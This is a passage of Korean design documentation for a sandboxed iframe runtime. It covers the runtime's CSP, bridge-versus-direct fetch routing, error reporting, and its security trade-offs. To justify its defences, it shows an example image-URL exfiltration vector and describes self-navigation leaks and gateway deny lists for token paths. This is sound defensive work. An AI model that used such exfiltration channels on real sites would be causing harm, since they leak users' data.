  `BAD_REQUEST`로 거절합니다(`validateReport`).
- **phase 게이트가 없습니다.** `log`(real에서 버림)와 달리 real에서도 처리합니다.
- 검증한 값은 호스트 옵션 `onTemplateReport(report)`로 넘깁니다. 프레임 세션(호스트 하나)당 5건(`REPORTS_PER_SESSION`)까지만
  부르고, 넘치는 보고는 성공으로 답하되 조용히 버립니다. 콜백이 없어도 성공으로 답합니다.
- 귀속은 호스트가 합니다. 프레임이 덧붙인 URL 등은 버리고 `{ kind, message, frames, count }`만 넘기므로, 임베더는 자기가
  띄운 templateUrl로 묶습니다. message·frames는 템플릿이 만든 문자열이라 텍스트로만 다루고 밖으로 보내기 전 스크러빙합니다.

프레임 쪽은 `createSrcdoc` 부트스트랩이 항상 수집기(`installErrorReport`)를 엔트리보다 먼저 설치합니다.

- 전역 `error`·`unhandledrejection`과 엔트리 script `onerror`(kind `load`, 기존 `log` 요청도 그대로 보냅니다)를 잡습니다.
- message는 300자, 스택은 프레임 꼴인 줄만 10개·각 200자로 자릅니다. ev.error가 없으면 `filename:lineno:colno`를 씁니다.
- fingerprint(kind + 숫자를 뺀 message + 첫 프레임)마다 한 번만 보냅니다. 첫 발생 뒤 1초(`REPORT_FLUSH_DELAY_MS`) 동안
  같은 fingerprint는 count로 묶고(100까지), 보낸 뒤의 반복은 버립니다. 서로 다른 fingerprint 5건에 닿으면 리스너를 해제합니다.
- 교차 origin 번들의 에러는 브라우저가 "Script error."로 가립니다. `createSrcdoc({ crossOrigin: 'anonymous' })`를 주면 엔트리
  script에 `crossOrigin`을 둬 메시지·스택이 보입니다. assetOrigin이 CORS(`Access-Control-Allow-Origin`)로 응답해야 하며,
  아니면 엔트리 로드 자체가 실패하므로 확인한 환경에서만 켭니다. 기본은 속성 없음(종전과 같은 문서).

## 프레임 문서

`createSrcdoc`가 만드는 문서는 CSP로 프레임이 불러올 수 있는 것을 좁힙니다. 스크립트는 nonce가 붙은
부트스트랩과 `assetOrigin`의 번들만 실행됩니다. 부트스트랩은 브리지 클라이언트를 설치하고 init을 받은 뒤
엔트리를 로드해 custom element를 붙이고, 문서 높이를 `resize`로 보고합니다.

```
default-src 'none'
script-src 'nonce-…' {assetOrigin}
style-src 'unsafe-inline' {assetOrigin}
img-src {assetOrigin} {mediaOrigins…} [https:] data: blob:
font-src {assetOrigin} data:
media-src {assetOrigin} {mediaOrigins…} blob:
connect-src https: wss:; frame-src {frameOrigins… | 'none'}; form-action 'none'; base-uri 'none'
```

- `connect-src`는 항상 `https: wss:`다(아래 "프레임 네트워크"). 평문 `http:`·`ws:`는 열지 않습니다. 토큰이 필요한 API는
  부트스트랩의 `__bstage_fetch__`가 브리지로 보내고, 그 밖의 https API는 템플릿이 프레임 안에서 직접 부릅니다.
  브리지 fetch(`__bstage_bridge__.fetch`)의 external 갈래(`allowExternal: true`)도 호환을 위해 그대로 남습니다.
- img-src·media-src에 맨 `https:`는 두지 않습니다 — 두면 `<img src="https://임의-origin/?d=…">`가 자유로운 GET
  유출 통로가 됩니다. 외부 이미지·미디어가 필요하면 `mediaOrigins`에 **정확한 https origin**만 넘깁니다
  (경로·쿼리·userinfo·와일드카드·대문자 호스트 불가, 최대 20개, 하나라도 틀리면 `TypeError`). font-src는 넓히지 않습니다.
- 외부 썸네일처럼 출처가 정해지지 않은 이미지가 필요하면 `imagesAnyHttps: true`로 img-src에만 `https:`를 더합니다.
  `connect-src`가 이미 `https:`라 프레임이 임의 https에 요청할 수 있으므로 이 옵션으로 유출 경로가 늘지는 않습니다.
  media-src·font-src는 그대로입니다. b.stage 웹은 켭니다.
- 임베드는 `frameOrigins`에 **정확한 https origin**만 넘깁니다(검증 규칙은 `mediaOrigins`와 같고 최대 10개). 기본은
  `frame-src 'none'`입니다. 임베드 프레임은 격리 프레임의 sandbox(`allow-scripts`, `allow-same-origin` 없음)를 물려받아
  출처·저장소가 필요한 플레이어는 동작하지 않습니다 — Spotify 임베드는 동작하고 YouTube 플레이어는 빈 화면입니다(2026-11 실측).
- 템플릿 웹폰트는 `fontStylesheets`로 넘깁니다. 플랫폼이 카탈로그 폰트를 assetOrigin에 미러링한 `fonts.css`만 받습니다 —
  origin이 assetOrigin과 같고, userinfo·쿼리·프래그먼트가 없고, 경로가 `…/_webfonts/v1/<slug>/<rev>/fonts.css` 모양이어야
  합니다(퍼센트 인코딩 불가, 최대 4개, 하나라도 틀리면 `TypeError`, 같은 주소는 한 번만). 주어진 순서대로 CSP meta 바로 뒤에
  `<link rel="stylesheet">`(crossorigin 속성 없음)로 실립니다. style-src·font-src가 이미 assetOrigin을 열어 두므로 CSP는
  바뀌지 않으며, 방문자는 외부 폰트 서버에 요청하지 않습니다. 주지 않으면 문서가 이전과 바이트 단위로 같습니다.
  - 프레임은 opaque origin(`Origin: null`)이고 `@font-face` 파일 요청은 항상 CORS 모드입니다. assetOrigin이 woff2 응답에
    `Access-Control-Allow-Origin: *`를 주지 않으면 스타일시트는 실려도 폰트는 조용히 대체 글꼴로 떨어집니다.
  - 링크는 부트스트랩 스크립트 앞이라 스타일시트 응답만큼 부트스트랩이 늦어집니다(최대 4개, 같은 CDN의 작은 CSS).
- **CSP는 심층 방어이지 경계가 아닙니다.** 프레임은 자기 자신을 다른 URL로 이동(`location = …`)시킬 수 있고, 이 내비게이션은
  CSP로 막히지 않으므로 URL에 실은 데이터는 여전히 밖으로 나갈 수 있습니다. 실제 경계는 **자격증명(토큰·쿠키)이 프레임에
  절대 들어가지 않습니다**는 것입니다 — 인증은 호스트의 `fetchImpl`이 붙이고, 토큰을 응답으로 돌려주는 인증 경로는
  게이트웨이 거절 목록(`gatewayDenyPrefixes`·`gatewayDenySegments`)으로 막습니다. 프레임에 넘기는 init·이벤트·응답에 민감 정보를 싣지 않습니다.

### 프레임 네트워크 (항상 적용)

결정(2026-10-21, 2026-10-22에 옵트인 제거): 격리 프레임에서 **토큰이 필요한 정해진 API만 브리지**로 보내고(호스트가 팬 토큰을 붙입니다),
**그 밖의 API는 템플릿이 프레임 안에서 직접** 부릅니다. 호스트 옵션은 없습니다 — `createSrcdoc`로 만든 모든 프레임(콘솔 미리보기 포함)이
이 규칙으로 돕니다. (0.3.0에서 추가한 `directNetwork` 옵트인과 `buildFrameCsp`의 4번째 인자 `FrameCspOptions`는 다음 minor에서 없앴습니다. 넘기던 호스트는 인자를 지우면 됩니다.)

동작:

- CSP `connect-src https: wss:`. `http:`·`ws:`는 열지 않습니다. `img-src`·`media-src`·`font-src`는 위처럼 좁게 두고
  `frame-src 'none'`·`form-action 'none'`·`base-uri 'none'`도 그대로입니다.
- 부트스트랩이 템플릿 코드보다 먼저 `globalThis.__bstage_fetch__`(쓰기 불가)를 설치합니다. inline 모드용으로 쓰인 템플릿이
  부르는 그 이름입니다. `new URL(input, hostOrigin)`으로 정규화한 뒤 갈래를 나눕니다.

| 목적지                                                                | 갈래                                                                                                  |
| --------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------- |
| hostOrigin + 경로가 init `gatewayPrefixes` 안(예: `['/gw/']`)         | 브리지 fetch(기존 프로토콜, 호스트가 다시 판정하고 토큰을 붙입니다)                                   |
| origin이 init `partnerOrigins`와 정확히 일치                          | 브리지 fetch(`partnerFetchImpl`)                                                                      |
| 그 밖의 https                                                         | 프레임의 원래 `fetch`(부트스트랩 때 잡은 참조), `credentials: 'omit'`·`referrerPolicy: 'no-referrer'` |
| hostOrigin의 게이트웨이 밖 경로, https가 아닌 스킴(http·data·blob 등) | `TypeError`(혼동을 막으려고 직접 보내지 않습니다)                                                     |

- init에 `gatewayPrefixes`(호스트 `policy.gatewayPrefixes`)가 실립니다. 판정의 정본은 여전히 호스트 정책이고, 프레임 라우터는
  보낼 길만 고릅니다. 필드가 없는 옛 호스트면 hostOrigin 요청은 경로와 무관하게 브리지로 보냅니다.
- 라우터는 판정·전송에 쓰는 전역(`fetch`·`URL`과 그 접근자·`String.prototype.slice`·`Promise.prototype.then`·`Object.assign`)과
  init의 라우팅 목록 사본을 부트스트랩 때 잡아 둡니다. 템플릿이 나중에 전역·프로토타입·`getInit()` 객체를 바꿔도 갈래는 바뀌지 않습니다(테스트로 고정).
  갈래가 바뀌더라도 토큰은 새지 않습니다 — 브리지로 간 요청은 호스트가 따로 판정하고, 직접 간 요청에는 토큰이 없습니다.
- **일반 `fetch`·`XMLHttpRequest`·`navigator.sendBeacon`의 `/svc`**: init `gatewayPrefixes`에 없는 hostOrigin의 `/svc` 경로를 부트스트랩이
  막습니다(`fetch`는 `TypeError` reject, `open`은 `TypeError`, `sendBeacon`은 `false`와 콘솔 경고). `/svc/`를 허용한 배치와
  `gatewayPrefixes`를 싣지 않는 옛 호스트에서는 막지 않습니다. 실수를 막는 장치이며 보안 경계가 아닙니다.
- 직접 호출에 인증 헤더를 **붙이지 않습니다.** 템플릿이 스스로 넣은 헤더는 그대로 갑니다.
- `__bstage_bridge__.fetch`(브리지 fetch)와 호스트의 external 갈래(`allowExternal`)는 그대로 동작합니다(호환).
- core `BstageClient`는 프레임 안에서 계속 브리지 fetch를 씁니다 — 기본 목적지가 게이트웨이(`gatewayBase`)라 토큰이 필요한 쪽입니다.
  `baseUrl`을 외부로 바꾼 `BstageClient`는 브리지의 external 갈래로 중계되므로 호스트가 `allowExternal: true`여야 합니다.
  외부를 직접 부르려면 `__bstage_fetch__`나 `fetch`를 씁니다(`config.fetch: globalThis.__bstage_fetch__`도 됩니다).

**보안상 맞바꾼 것(정직하게)** — 아래는 이 결정으로 열린 것입니다. 끄는 스위치는 없으므로 프레임을 띄우는 모든 호스트가 아래 조건을 갖춥니다.

- **직접 호출에는 브리지 정책이 적용되지 않습니다.** 사설 IP·IP 리터럴·`localhost`·내부 이름 거절, 분당·동시 요청 상한,
  요청·응답 본문 상한이 없습니다. 프레임이 가진 데이터는 임의 https로 나갈 수 있고(이전에도 `allowExternal`·자기 내비게이션으로
  가능했습니다), 사설망 접근은 브라우저의 Local Network Access에 맡깁니다.
- **요청은 `Origin: null`로 나갑니다**(sandbox opaque origin). 직접 부를 API는 CORS에서 `*` 또는 `null`을 허용해야 응답을 읽을 수 있습니다.
  `null`을 credentials와 함께 허용하는 CORS는 다른 sandbox 문서에도 열리는 것이므로 API 쪽에서 피합니다.
- **토큰은 여전히 프레임에 들어가지 않습니다.** 팬 토큰·쿠키는 호스트 `fetchImpl`·`partnerFetchImpl`이 브리지 요청에만 붙입니다.
- **같은 origin 게이트웨이·`/svc`는 브리지로만** 갑니다 — 단 이것은 `__bstage_fetch__` 라우터의 보장입니다. 전역 `fetch`·`XMLHttpRequest`·
  `navigator.sendBeacon`은 위의 `/svc` 차단 말고는 그대로이고 `EventSource`·`WebSocket`은 손대지 않으며 CSP `https:`는 hostOrigin도 포함하므로, 템플릿은 hostOrigin에
  직접(`credentials: 'include'`, `mode: 'no-cors'`, `sendBeacon`은 항상 자격증명 포함) 요청을 보낼 수 있습니다. 이 요청은 브리지의
  거절 규칙(`gatewayDenyPrefixes`·`gatewayDenySegments`)·상한을 거치지 않습니다. opaque origin에서 나가 cross-site로 취급되므로
  **`SameSite=None` 쿠키만** 실리고, 응답은 호스트 CORS가 `null`을 허용하지 않으면 읽히지 않습니다(부작용은 일어날 수 있습니다).
  그래서 프레임을 띄우는 호스트는 ① 호스트 origin 쿠키를 `SameSite=Lax`/`Strict`로 두고(`None` 쿠키는 이 직접 요청에 실립니다 — 권장 후속 조치)
  ② CORS에 `null` origin을 허용하지 않으며 ③ 쿠키로 인증하는 상태 변경 엔드포인트에 CSRF 방어를 유지합니다.
- 토큰을 응답 본문으로 돌려주는 경로(토큰 갱신 등)는 브리지의 게이트웨이 거절 규칙으로 계속 막힙니다 — 직접 호출로는 토큰이 없으니 닿아도 얻을 것이 없습니다.

프레임 안 제약: 쿠키·`localStorage`·호스트 DOM에 접근할 수 없습니다(opaque origin — 영속 저장은 위 "storage"). 번역 사전은 CDN이 아니라
호스트가 init·`locale` 이벤트의 `translations`로 넘깁니다. 브리지 모드의 `fetchTranslations`는 **현재 locale 사전만**
돌려주고, 다른 locale(폴백 체인의 `en`·`ko` 등)은 빈 사전 `{}`입니다. 같은 locale에 사전만 새로 와도 `useBstageTranslations`가 다시 읽습니다.

## 개발 메모

프레임 런타임(`src/frame/runtime.ts`·`createBridgeFetch.ts`)은 `Function.prototype.toString()`으로 srcdoc에 심기는 자기완결 함수입니다. 바깥 식별자를 참조하거나 헬퍼가 주입되는 문법을 쓰지 않습니다. 코드를 주입하는 커버리지 계측(istanbul)은 직렬화를 깨므로 v8 커버리지만 씁니다.
